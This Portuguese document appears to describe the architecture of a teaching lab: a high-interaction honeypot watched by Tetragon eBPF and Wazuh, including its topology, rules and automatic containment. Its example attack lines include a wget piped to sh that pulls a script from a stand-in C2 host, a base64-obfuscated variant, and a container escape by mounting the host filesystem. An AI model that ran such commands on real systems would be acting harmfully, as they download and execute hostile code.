# Arquitetura

Um **honeypot** é um sistema-isca: parece um servidor vulnerável, atrai o atacante e registra tudo o que ele faz. Este lab é um honeypot de **alta interação**: o atacante ganha um terminal de verdade e uma API Docker de verdade. O lab tem três camadas e dois "olhos":

- **Tetragon (eBPF):** observa, dentro do kernel da VM 101, cada programa executado e, com as políticas que você escrever, arquivos, conexões e chamadas do kernel. Sabe de que camada veio cada evento.
- **Wazuh:** recebe os eventos, aplica regras, junta eventos no tempo (cadeias de ataque), mostra os alertas num painel e reage.

## Máquinas e camadas

```
Rede do lab (Proxmox: a rede de casa, vmbr0 | VirtualBox: Rede NAT HoneypotNAT 10.0.50.0/24)
 │
 ├─ VM 101 "EBPF" (IP_101) ─── camada L1: o "servidor" do honeypot
 │   ├─ Tetragon (contêiner privilegiado): sensor eBPF no kernel, instalado sem políticas
 │   ├─ agente Wazuh: envia os eventos para a VM 102 (porta 1514)
 │   ├─ SSH administrativo: porta 22 (só você)
 │   └─ host-falso (L2, contêiner Sysbox "srv-docker-01") ── A ISCA
 │        ├─ SSH fraco: IP_101:2222  (admin/admin, root/123456)
 │        ├─ API Docker sem senha: IP_101:2375
 │        └─ contêineres do atacante (L3): alpine, ubuntu, ...
 │
 ├─ VM 102 "wazuh" (IP_102) ── manager + indexer + painel
 │
 └─ atacante (IP_103) ── origem dos ataques de teste (CT 103 no Proxmox; VM no VirtualBox)
```

### Topologia e portas

Cada seta é uma comunicação de rede, com a porta. As setas tracejadas acontecem **dentro** de uma máquina.

```mermaid
flowchart LR
  PC["Seu computador<br/>(PowerShell, navegador)"]
  ATK["Atacante<br/>CT 103 / VM atacante<br/>atacante.py"]

  subgraph V101["VM 101 'EBPF' - L1, o servidor do honeypot"]
    direction TB
    subgraph ISCA["host-falso - L2, a isca (contêiner Sysbox)"]
      SSHD["sshd real<br/>admin/admin, root/123456"]
      DKD["dockerd da isca<br/>API sem senha"]
      L3["Contêineres do atacante - L3"]
      DKD -.cria.-> L3
    end
    TET["Tetragon v1.7.0<br/>sensor eBPF"]
    AGT["Agente Wazuh"]
    COR["hp-corte-sessao<br/>respondedor do corte"]
    TET -.eventos JSON em arquivo.-> AGT
    TET -.stream gRPC.-> COR
  end

  subgraph V102["VM 102 'wazuh'"]
    MGR["Wazuh manager<br/>decoders + regras 110000+"]
    IDX["Wazuh indexer"]
    DSH["Wazuh dashboard"]
    REC["hp-webhook-receptor<br/>127.0.0.1:8099"]
    MGR -.alertas.-> IDX
    DSH -.consulta.-> IDX
    MGR -.integração, nível 12 ou mais.-> REC
    IDX -.Notifications.-> REC
  end

  ATK -- "SSH 2222" --> SSHD
  ATK -- "HTTP 2375" --> DKD
  AGT -- "1514/tcp eventos<br/>e ordens de Active Response" --> MGR
  PC -- "SSH 22" --> V101
  PC -- "SSH 22" --> V102
  PC -- "HTTPS 443 painel" --> DSH
```

- No **VirtualBox**, as setas que saem do seu computador passam por `127.0.0.1` (portas 2201, 2202, 2203 e 8443). As portas 2222 e 2375 da isca **não** são redirecionadas: só o atacante as alcança.
- O agente se registra no manager pela porta **1515** (uma vez, na Fase 5) e depois usa só a **1514**, nos dois sentidos.

### Quem faz o quê

| Máquina | Componente | Papel | Fala com |
|---|---|---|---|
| VM 101 | **Tetragon** (contêiner privilegiado) | Carrega os programas eBPF no kernel, recebe os eventos e grava cada um como uma linha JSON em `/var/log/tetragon/tetragon.log`. Carrega políticas ao vivo pelo socket gRPC `/var/run/tetragon/tetragon.sock` (comando `tetra`). | o kernel; o agente (pelo arquivo); o `hp-corte-sessao` (pelo gRPC) |
| VM 101 | **Agente Wazuh** | Lê os arquivos de log e manda cada linha ao manager. Recebe do manager a ordem de rodar a Active Response (a escalada). | o manager, pela porta 1514 |
| VM 101 | **`hp-escalada-contencao.sh`** (Active Response) | Roda quando o manager manda. Confere o hash e carrega no Tetragon cada política de `/usr/local/lib/hp/contencao`. | o Tetragon, pelo `tetra` |
| VM 101 | **`hp-corte-sessao`** | Lê o stream do Tetragon. Quando a política de corte mata um `wget`/`curl` numa sessão SSH da isca, acha o `sshd` daquela sessão e o mata. | o Tetragon, pelo gRPC |
| VM 101 | **`hp-l2-log`**, **`hp-tetragon-log`** | Copiam para arquivos (`/var/log/hp/`) o log do `sshd` e do `dockerd` da isca e o log do próprio Tetragon, para o agente ler. | os arquivos lidos pelo agente |
| VM 101 | **`hp-periodo`**, **`hp-politicas-hash`** | Ferramentas do operador: carregar ou tirar políticas, ligar o corte, gerar os hashes. | o Tetragon, pelo `tetra` |
| L2 | **`sshd`** e **`dockerd`** da isca | O alvo. Rodam de verdade os comandos do atacante. | o atacante |
| VM 102 | **Wazuh manager** | Decodifica cada linha, aplica as regras (família 110000), correlaciona no tempo (cadeias) e decide a resposta. | o agente (1514); o indexer; o receptor |
| VM 102 | **Wazuh indexer** e **dashboard** | Guardam os alertas e os mostram no painel. O plugin Notifications do indexer manda mensagens ao receptor. | o navegador (443); o receptor |
| VM 102 | **`hp-webhook-receptor`** | Recebe os webhooks e grava cada um em `/var/log/hp-webhook/recebidos.jsonl`. Faz o papel de um Slack ou Teams. | o manager e o indexer |
| Atacante | **`atacante.py`** | Gera os ataques de teste: perfil A (reconhecimento) e perfil B (download e execução). | a isca (2222) |

### Como o Tetragon usa o eBPF

```mermaid
flowchart TB
  subgraph US["Espaço do usuário - VM 101"]
    POL["Políticas TracingPolicy (YAML)<br/>tetra tracingpolicy add"]
    AGTT["Agente Tetragon<br/>lê os eventos, junta o contexto:<br/>processo, pais, contêiner, namespaces"]
    OUT["Saídas: tetragon.log (JSON)<br/>e stream gRPC"]
  end
  subgraph KS["Kernel Linux 7.0 - VM 101"]
    HOOKS["Ganchos: execve e exit (sempre ligados),<br/>kprobes, tracepoints e LSM (pelas políticas)"]
    PROG["Programas BPF: filtram no kernel<br/>(matchArgs, matchBinaries, namespaces)"]
    MAPS["Mapas BPF: estado e configuração<br/>dos filtros; ring buffer para os eventos"]
    ACT["Ações no kernel: Post (registra),<br/>Sigkill (mata), Override (nega a chamada)"]
  end
  PROC["Processos de L1, L2 e L3"] -- "chamada de sistema" --> HOOKS
  POL -- "compila e carrega" --> PROG
  HOOKS --> PROG
  PROG <--> MAPS
  PROG --> ACT
  MAPS -- "só o que casa com o filtro" --> AGTT
  AGTT --> OUT
```

- **Sem nenhuma política**, o Tetragon já registra cada `execve` (`process_exec`) e cada fim de processo (`process_exit`). É assim que o lab sai da instalação.
- **Com uma política**, o filtro roda **dentro do kernel**: o que não casa é descartado ali e não custa nada ao espaço do usuário. A ação (`Sigkill`, `Override`) acontece **na hora da chamada**, antes de ela terminar. Isso é a contenção **síncrona**.
- O Tetragon **não guarda memória** entre eventos: não sabe que "houve um login há 20 s". A correlação no tempo fica no Wazuh, que reage depois (contenção **assíncrona**).

### O caminho de um evento

O atacante roda `wget` dentro da isca, por SSH:

```mermaid
sequenceDiagram
  autonumber
  participant A as Atacante
  participant S as sshd da isca (L2)
  participant K as Kernel da VM 101
  participant T as Tetragon
  participant G as Agente Wazuh
  participant M as Manager (VM 102)
  participant P as Painel
  A->>S: SSH 2222, login root/123456
  S->>K: execve /usr/bin/wget
  K->>T: gancho execve, evento process_exec
  T->>T: junta pais, uid, namespaces, contêiner
  T->>G: linha JSON no tetragon.log
  G->>M: 1514/tcp
  M->>M: decoder tetragon, regras 110000, 110005 e 110010
  M->>P: alerta guardado no indexer
```

O login do passo 1 segue outro caminho: o `sshd` da isca escreve no journal de L2, o `hp-l2-log` copia para `/var/log/hp/l2-ssh.log`, e o agente envia. No manager, ele vira a regra 110040.

### A escalada (contenção assíncrona)

```mermaid
sequenceDiagram
  autonumber
  participant A as Atacante
  participant L2 as Isca (L2)
  participant M as Manager (VM 102)
  participant G as Agente (VM 101)
  participant AR as hp-escalada-contencao.sh
  participant T as Tetragon
  A->>L2: ssh admin@isca docker ps
  L2-->>M: login (110040) e uso do Docker (110011)
  M->>M: cadeia no tempo: 110041 (10 min) ou 110042 (30 s)
  M->>G: Active Response hp-escalada, pela 1514
  G->>AR: executa
  AR->>AR: confere o SHA256SUMS da pasta contencao
  AR->>T: tetra tracingpolicy add, para cada política
  T-->>A: daqui em diante, o Tetragon bloqueia no kernel
  AR-->>M: registro no active-response.log (110033), políticas carregadas (110032)
```

### O corte de sessão (contenção síncrona + respondedor)

```mermaid
sequenceDiagram
  autonumber
  participant A as Atacante
  participant S as sshd da sessão (L2)
  participant K as Kernel da VM 101
  participant T as Tetragon
  participant C as hp-corte-sessao
  A->>S: wget -qO- http://c2.evil/bot.sh | sh
  S->>K: execve wget
  K->>K: a política corte-sessao casa: Sigkill no wget
  K->>T: evento da política
  T->>C: stream gRPC
  C->>C: acha o sshd da sessão entre os ancestrais
  C->>S: SIGKILL
  S-->>A: a conexão cai (SESSAO CAIU)
```

### Os dois caminhos do webhook

```mermaid
flowchart LR
  AL["Alerta de nível 12 ou mais"] --> INT["wazuh-integratord<br/>custom-webhook"]
  INT -- "POST 127.0.0.1:8099/wazuh" --> REC["hp-webhook-receptor"]
  MON["Monitor ou canal do painel<br/>(Notifications)"] -- "POST 127.0.0.1:8099/notifications" --> REC
  REC --> ARQ["/var/log/hp-webhook/recebidos.jsonl"]
```

**Acesso a partir do seu computador:**
- **Proxmox:** as máquinas estão na rede de casa; você as acessa pelo IP de cada uma.
- **VirtualBox:** as máquinas estão na Rede NAT; você as acessa por portas redirecionadas em `127.0.0.1` (2201, 2202, 2203 e 8443 para o painel). A isca (2222 e 2375) **não** é redirecionada: só o atacante a alcança.

## Por que a isca é o `sshd` real (alta interação)

A isca SSH não é um programa que **imita** um servidor (como os honeypots de baixa interação, que respondem com textos prontos). É o **`sshd` do Ubuntu** rodando dentro de um contêiner Sysbox que se comporta como uma máquina inteira (com systemd e Docker dentro).

- **Os comandos executam de verdade.** Quando o atacante digita `uname`, `wget` ou `docker run`, o programa roda na isca, com a saída real. O atacante não percebe que está numa isca pelas respostas.
- **O Tetragon vê cada comando.** Como cada comando é um processo de verdade no kernel da VM 101, o Tetragon registra o programa, os argumentos, o usuário e a camada, **mesmo** quando o atacante esconde o comando (ex.: `echo <base64> | base64 -d | sh`: o log do `sshd` só mostra o login, mas o Tetragon vê o `wget` com a URL). Um honeypot que só imita não teria esses eventos.
- **O preço:** o que o atacante roda é real. Por isso a isca fica isolada do kernel por camadas: o Sysbox (o root da isca é o uid 165536 na VM 101) e os namespaces do Linux; e o Tetragon pode **matar** processos e **negar** operações (políticas de contenção e corte).

## Os três fluxos

1. **Ataque.** O atacante acha a isca (portas 2222 e 2375), entra com uma senha fraca ou usa a API Docker, cria contêineres (L3) e tenta escapar para o "servidor" (montando `/` dentro de um contêiner) ou baixar um programa (`wget http://c2.evil/bot.sh`). O endereço `c2.evil` aponta, dentro da isca, para `192.0.2.1`, que não existe: o download de teste nunca baixa nada.
2. **Telemetria.** O Tetragon vê cada ação no kernel da VM 101 e grava o evento. O agente do Wazuh manda o evento ao manager, que decodifica, aplica as regras (família 110000) e guarda o alerta. Todo evento do Tetragon vira pelo menos o alerta 110000 (nível 3). Campos: `docs/CAMPOS.md`. Regras: `docs/REGRAS.md`.
3. **Resposta.**
   - **Escalada automática:** uma **cadeia** (ex.: entrar por SSH e usar o Docker; criar contêiner e escrever no sistema) faz o Wazuh mandar o agente carregar ao vivo, no Tetragon, as políticas da pasta `/usr/local/lib/hp/contencao`.
   - **Corte de sessão:** quando ligado, a política de corte mata o `wget`/`curl` numa sessão SSH da isca, e um respondedor derruba a sessão inteira.
   - **Webhook:** os alertas graves (nível ≥ 12) vão para um receptor, pela integração do manager; e o painel pode mandar mensagens ao mesmo receptor pelo Notifications.

## Tetragon × Wazuh

| | Tetragon | Wazuh |
|---|---|---|
| Onde | kernel da VM 101 | VM 102 |
| Como decide | evento a evento, na hora, sem memória | junta eventos no tempo (correlação) |
| Pode | observar, matar o processo, negar a operação | alertar, reagir (Active Response), enviar webhook |
| Exemplo | "este `wget` está numa sessão SSH da isca: mata" | "houve login e uso do Docker em 30 s: carregue a contenção" |

## Como as camadas se distinguem nos eventos

- **L1:** processos do namespace de usuário do próprio host (`ns.user.inum = 4026531837`).
- **L2:** outro namespace de usuário e **sem** o campo `docker`.
- **L3:** o mesmo namespace de L2, **com** o campo `docker` (id do contêiner).

## Limites desta versão

- **A isca tem saída de rede.** Não há firewall para ela: L2 e L3 alcançam a internet e a rede onde o lab está (no Proxmox, a rede de casa; no VirtualBox, a internet pela Rede NAT e, por ela, a rede da faculdade). Um atacante real que entrasse poderia usar a isca para atacar outros sistemas. Use o lab só com o atacante de teste, e desligue a VM 101 quando não estiver usando.
- **No Proxmox, a isca fica visível para toda a rede de casa.** No VirtualBox, só para as VMs da Rede NAT.
- **O Tetragon é instalado sem políticas:** sem elas, as regras de arquivo, conexão, contenção, corte e reconhecimento ficam sem eventos (`docs/REGRAS.md`, coluna "Depende de").
- **O primeiro passo de uma cadeia passa.** A contenção da escalada leva alguns segundos para carregar e vale **a partir** dali. Para bloquear desde o início, use o período de contenção (`OPERACAO.md`).
- **Volume:** todo evento do Tetragon vira alerta. Custo em `docs/CAMPOS.md`.
